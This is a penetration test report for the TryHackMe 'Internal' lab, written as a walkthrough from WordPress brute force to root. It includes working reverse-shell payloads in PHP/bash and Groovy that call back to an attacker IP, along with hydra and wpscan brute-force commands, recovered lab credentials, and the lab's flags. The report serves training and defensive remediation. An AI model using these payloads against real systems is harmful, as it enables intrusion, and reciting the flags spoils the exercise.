# Penetration Test Report — "Internal"

**Engagement:** Internal (TryHackMe assessment environment)
**Prepared by:** Will Lawson
**Assessment type:** Black-box (External / Web App / Internal)
**Target:** `internal.thm` — `10.145.157.138`
**Date of testing:** 02 December 2026
**Methodology:** PTES (Penetration Testing Execution Standard) · **Severity scoring:** CVSS v3.1
**Classification:** Confidential

---

## 1. Executive Summary

A black-box penetration test was performed against a client environment scheduled for production release in three weeks. The tester was provided only a single in-scope IP address and instructed to operate from the perspective of an unauthenticated, external malicious actor.

The assessment identified a **full compromise chain** resulting in `root`-level access to the host. Starting from an exposed WordPress installation with a weak administrative password, the tester achieved remote code execution, pivoted laterally via credentials stored in cleartext on disk, tunneled into an internal-only Jenkins service, gained code execution on a Docker container, and finally recovered `root` credentials that had been stored in a plaintext note.

Both proof flags were recovered:

| Flag | Value |
|------|-------|
| `user.txt` | `THM{int3rna1_fl4g_1}` |
| `root.txt` | `THM{d0ck3r_d3str0y3r}` |

**Overall risk rating: Critical.** The environment is **not** fit for production release in its current state. The compromise required no custom exploits — only weak credentials, cleartext secrets, and an exposed administrative interface. Remediation guidance is provided in Section 6.

---

## 2. Scope & Rules of Engagement

| Item | Detail |
|------|--------|
| In-scope host | `10.145.157.138` (`internal.thm`) — the only in-scope asset |
| Objectives | Recover `user.txt` and `root.txt`; enumerate and document all vulnerabilities |
| Allowances | Any tools/techniques permitted; `/etc/hosts` modified to resolve `internal.thm` |
| Constraints | Testing limited strictly to the assigned IP |
| Methodology | PTES phases: Intelligence Gathering → Vulnerability Analysis → Exploitation → Post-Exploitation → Reporting |

Host resolution was configured per the scope allowance:

```bash
echo "10.145.157.138  internal.thm" | sudo tee -a /etc/hosts
```

---

## 3. Findings Summary

Severity is assigned per **CVSS v3.1** base scores.

| # | Finding | CVSS v3.1 | Severity |
|---|---------|-----------|----------|
| F-01 | WordPress admin account with weak, dictionary-crackable password | 9.8 | **Critical** |
| F-02 | Authenticated RCE via WordPress Theme Editor (writable active theme) | 7.2 | **High** |
| F-03 | Cleartext credentials stored on disk (`/opt/wp-save.txt`) | 7.5 | **High** |
| F-04 | Internal Jenkins service with weak, brute-forceable credentials | 9.8 | **Critical** |
| F-05 | Jenkins Script Console exposed to authenticated users (RCE by design) | 8.8 | **High** |
| F-06 | Cleartext `root` credentials stored on disk (`/opt/note.txt`) | 9.1 | **Critical** |
| F-07 | Outdated / end-of-life software (WordPress 5.4.2, Apache 2.4.29, OpenSSH 7.6) | 5.3 | **Medium** |
| F-08 | Password reuse pattern across accounts (`...guM!@#123`) | 5.9 | **Medium** |

---

## 4. Methodology & Tooling

Testing followed the **PTES** kill-chain: Intelligence Gathering → Vulnerability Analysis → Exploitation → Post-Exploitation → Reporting. All activity was performed from a Kali attack host over the TryHackMe VPN.

**Tools used:** `nmap`, `gobuster`, `wpscan`, `hydra`, `curl`, `ssh`, `netcat`, native WordPress/Jenkins functionality.

---

## 5. Detailed Walkthrough (with Evidence)

### 5.1 Reconnaissance — Port & Service Discovery

A full TCP port scan with service/version detection was run against the target.

```bash
nmap -sC -sV -p- -T4 -oN nmap_internal.txt internal.thm
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Observation:** Only SSH (22) and HTTP (80) exposed. Port 80 served the default Apache "It works" page, indicating real content was hosted in non-root web paths (**F-07**: all three network services are running outdated versions).

### 5.2 Web Content Discovery

Directory brute-forcing revealed the hidden application structure.

```bash
gobuster dir -u http://internal.thm \
  -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt \
  -t 50 -x php,txt,html -o gobuster_internal.txt
```

```
/blog          (Status: 301)  -> http://internal.thm/blog/
/wordpress     (Status: 301)  -> http://internal.thm/wordpress/
/phpmyadmin    (Status: 301)  -> http://internal.thm/phpmyadmin/
/javascript    (Status: 301)
/server-status (Status: 403)
```

**Observation:** A WordPress blog, a second WordPress path, and an exposed **phpMyAdmin** instance were discovered. The blog was selected as the primary target.

### 5.3 WordPress Enumeration

```bash
wpscan --url http://internal.thm/blog/ --enumerate u
```

Key results:
- **WordPress 5.4.2** (insecure, released 2020-06-10) — **F-07**
- **XML-RPC enabled** at `/blog/xmlrpc.php` — enables high-speed credential brute-forcing
- **1 user identified: `admin`**

### 5.4 F-01 — Credential Brute-Force (Critical)

With a valid username and XML-RPC enabled, an offline wordlist attack was run against the login.

```bash
wpscan --url http://internal.thm/blog/ --usernames admin \
  --passwords /usr/share/wordlists/rockyou.txt --max-threads 50
```

```
[SUCCESS] - admin / my2boys

[!] Valid Combinations Found:
 | Username: admin, Password: my2boys
```

**Result:** The administrator password `my2boys` was recovered from `rockyou.txt` in seconds. This single weak credential is the root cause of the entire compromise.

### 5.5 F-02 — Authenticated RCE via Theme Editor (High)

With administrative access, the built-in **Appearance → Theme Editor** was abused to write PHP into a server-executed file. The active theme (**Twenty Seventeen**) was writable by the web server; the `404.php` template was overwritten with a reverse shell (`404.php` chosen to avoid impacting the live site).

Payload written to `wp-content/themes/twentyseventeen/404.php`:

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/192.168.128.60/4444 0>&1'"); ?>
```

Listener and trigger:

```bash
# Attacker
nc -lvnp 4444

# Trigger the payload
curl http://internal.thm/blog/wp-content/themes/twentyseventeen/404.php
```

```
connect to [192.168.128.60] from (UNKNOWN) [10.145.157.138] 35524
www-data@internal:/var/www/html/wordpress/wp-content/themes/twentyseventeen$
```

**Result:** Remote code execution as `www-data`.

### 5.6 F-03 — Cleartext Credentials on Disk (High)

Post-exploitation enumeration of `/opt` revealed a plaintext credential file.

```bash
cat /opt/wp-save.txt
```

```
Bill,
Aubreanna needed these credentials for something later. Let her know you have them and where they are.

aubreanna:bubb13guM!@#123
```

**Result:** Valid SSH credentials for user `aubreanna` recovered (**F-03**, and the first instance of the reuse pattern noted in **F-08**).

### 5.7 Lateral Movement & User Flag

```bash
ssh aubreanna@internal.thm
# password: bubb13guM!@#123
```

```bash
aubreanna@internal:~$ cat user.txt
THM{int3rna1_fl4g_1}
```

> **USER FLAG:** `THM{int3rna1_fl4g_1}`

A note in the home directory revealed the next pivot point:

```bash
aubreanna@internal:~$ cat jenkins.txt
Internal Jenkins service is running on 172.17.0.2:8080
```

### 5.8 Pivoting to the Internal Jenkins Service

The Jenkins service was bound to an internal Docker network address (`172.17.0.2:8080`) and not reachable externally. SSH local port-forwarding was used to tunnel to it.

```bash
ssh -L 8080:172.17.0.2:8080 aubreanna@internal.thm
# Jenkins now reachable at http://localhost:8080
```

### 5.9 F-04 — Jenkins Credential Brute-Force (Critical)

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt -s 8080 127.0.0.1 \
  http-post-form "/j_acegi_security_check:j_username=^USER^&j_password=^PASS^&from=%2F&Submit=Sign+in:Invalid username or password"
```

```
[8080][http-post-form] host: 127.0.0.1   login: admin   password: spongebob
1 valid password found
```

**Result:** Jenkins admin credentials `admin:spongebob` recovered (**F-04**).

### 5.10 F-05 — RCE via Jenkins Script Console (High)

Authenticated Jenkins users can run arbitrary Groovy on the server via `/script` — this is intended functionality, but it grants immediate code execution and should never be reachable by low-value accounts.

Groovy reverse shell executed in the console:

```groovy
String host="192.168.128.60";int port=5555;String cmd="/bin/bash";Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

```bash
# Attacker
nc -lvnp 5555
connect to [192.168.128.60] from (UNKNOWN) [10.145.157.138] 49702
$ id
uid=1000(jenkins) gid=1000(jenkins) groups=1000(jenkins)
```

**Result:** Code execution as the `jenkins` user inside the Docker container.

### 5.11 F-06 — Cleartext Root Credentials & Full Compromise (Critical)

The Jenkins container was used to store `root` credentials in plaintext — ironically described in the note itself as a "layer of defense."

```bash
cat /opt/note.txt
```

```
Aubreanna,
Will wanted these credentials secured behind the Jenkins container since we have several layers of defense here.
Use them if you need access to the root user account.

root:tr0ub13guM!@#123
```

The recovered credentials were used to authenticate directly to the host as `root`:

```bash
ssh root@internal.thm
# password: tr0ub13guM!@#123

root@internal:~# cat /root/root.txt
THM{d0ck3r_d3str0y3r}
```

> **ROOT FLAG:** `THM{d0ck3r_d3str0y3r}`

---

## 6. Remediation Recommendations

**Immediate (pre-production blockers):**

1. **F-01 / F-04 — Enforce strong credentials.** Replace `my2boys` and `spongebob`. Mandate a strong password policy, deploy MFA on WordPress admin and Jenkins, and lock out accounts after repeated failures.
2. **F-03 / F-06 — Eliminate cleartext secrets on disk.** Remove `/opt/wp-save.txt` and `/opt/note.txt`. Move all secrets to a managed vault (e.g., HashiCorp Vault). "Hiding" credentials behind a container is not a security control.
3. **F-02 — Harden WordPress.** Disable the Theme/Plugin File Editor (`define('DISALLOW_FILE_EDIT', true);` in `wp-config.php`). Run the web server with least privilege so theme files are not writable at runtime.
4. **F-08 — Break the password-reuse pattern.** The `...guM!@#123` / reused structure let one leak cascade. Ensure every account and service uses a unique, randomly generated secret.

**Short term:**

5. **F-05 — Restrict Jenkins.** Apply role-based matrix authorization so ordinary users cannot reach the Script Console; keep Jenkins bound to localhost (as it is) and front it with authenticated access only.
6. **F-07 — Patch & upgrade.** Update WordPress (5.4.2 → current), Apache, and OpenSSH to supported versions. Disable XML-RPC if pingback/remote posting is not required, to blunt credential brute-forcing.
7. **Reduce web exposure.** Remove or restrict the public **phpMyAdmin** instance; it should never be internet-facing.

**Defensive:**

8. Add rate-limiting / WAF protection on the login endpoints and alert on brute-force patterns. Enable auditing on SSH and Jenkins authentication.

---

## 7. Conclusion

The "Internal" environment was compromised to `root` end-to-end without a single memory-corruption exploit or custom tooling. Every step leveraged a configuration or credential weakness: a guessable WordPress password, a writable active theme, secrets left in cleartext, a brute-forceable Jenkins instance, and plaintext `root` credentials. The layered network design (internal-only Jenkins, Docker isolation) provided no real protection because the secrets guarding each layer were trivially recoverable.

**This environment should not go to production until at minimum findings F-01 through F-06 are remediated.**

---

## Appendix A — Credentials Recovered

| Account | Credential | Source |
|---------|-----------|--------|
| WordPress `admin` | `my2boys` | rockyou brute-force |
| `aubreanna` (SSH) | `bubb13guM!@#123` | `/opt/wp-save.txt` |
| Jenkins `admin` | `spongebob` | hydra brute-force |
| `root` (SSH) | `tr0ub13guM!@#123` | `/opt/note.txt` |

## Appendix B — Compromise Path

`nmap` → `/blog` WordPress → admin brute-force → Theme Editor RCE (`www-data`) → `/opt/wp-save.txt` → SSH `aubreanna` (**user.txt**) → SSH tunnel to Jenkins → hydra → Script Console RCE (`jenkins`/docker) → `/opt/note.txt` → SSH `root` (**root.txt**).
